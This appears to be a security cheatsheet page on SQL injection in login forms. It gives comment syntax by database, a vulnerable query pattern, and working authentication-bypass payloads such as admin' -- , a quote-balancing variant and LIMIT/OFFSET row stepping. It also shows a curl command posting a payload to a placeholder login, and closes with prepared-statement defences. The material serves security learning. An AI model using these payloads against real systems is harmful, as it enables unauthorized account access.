---
title: SQL Injection — Basics & Auth
domain: Web
icon: fas fa-database
description: Understanding SQL authentication query logic, comment syntax, pagination, and prepared statements.
order: 16
---

[← Back to Cheatsheets](/cheatsheets/)

## SQL Comment Syntax by Database

Different SQL dialects use slightly different inline comment markers:

```text
SQLite / PostgreSQL / MSSQL :  --  (two hyphens)
MySQL / MariaDB             :  --  (two hyphens followed by a space) or #
Block comment (most DBs)    :  /* comment */
```

## Vulnerable Authentication Query Pattern

When a login handler concatenates raw input into SQL:

```text
SELECT id, username FROM users WHERE username = '$user' AND password = '$pass';
```

Entering a single quote (`'`) tests whether input is escaped or parameterized.

## Targeting a Specific Account (`admin`)

A generic tautology (`' OR '1'='1`) often returns the **first row** in the table (e.g., `user1`). Closing the literal on `admin` and commenting out the password check selects the `admin` row directly:

```text
Username : admin' -- 
Password : anything

Resulting query:
SELECT id, username FROM users WHERE username = 'admin' -- ' AND password = 'anything';
```

## Balancing Quotes Without Comments

If `--` or `#` is filtered, keep the trailing quote balanced while respecting `AND` / `OR` precedence:

```text
Username : ' OR username='admin' AND '1'='1
Password : anything

Resulting query:
SELECT * FROM users WHERE username = '' OR username='admin' AND '1'='1' AND password = '...';
```

## Stepping Through Rows with `LIMIT / OFFSET`

Iterate over rows in a table when only the first returned user is logged in:

```text
' OR 1=1 LIMIT 1 OFFSET 0 --   -> row 1 (e.g. user1)
' OR 1=1 LIMIT 1 OFFSET 1 --   -> row 2 (e.g. admin)
```

## Sending Form Inputs Cleanly with `curl`

Use `--data-urlencode` so spaces, quotes, and `#` are properly URL-encoded:

```text
$ curl -s -X POST "http://target.local/login" \
  --data-urlencode "username=admin' -- " \
  --data-urlencode "password=test"
Welcome back, admin!
```

## Defense: Parameterized Queries (Prepared Statements)

Always bind user inputs as parameters rather than interpolating strings into SQL:

```text
# PHP (PDO)
$stmt = $pdo->prepare('SELECT id, password_hash FROM users WHERE username = ?');
$stmt->execute([$username]);

# Python (sqlite3)
cur.execute("SELECT id, password_hash FROM users WHERE username = ?", (username,))
```
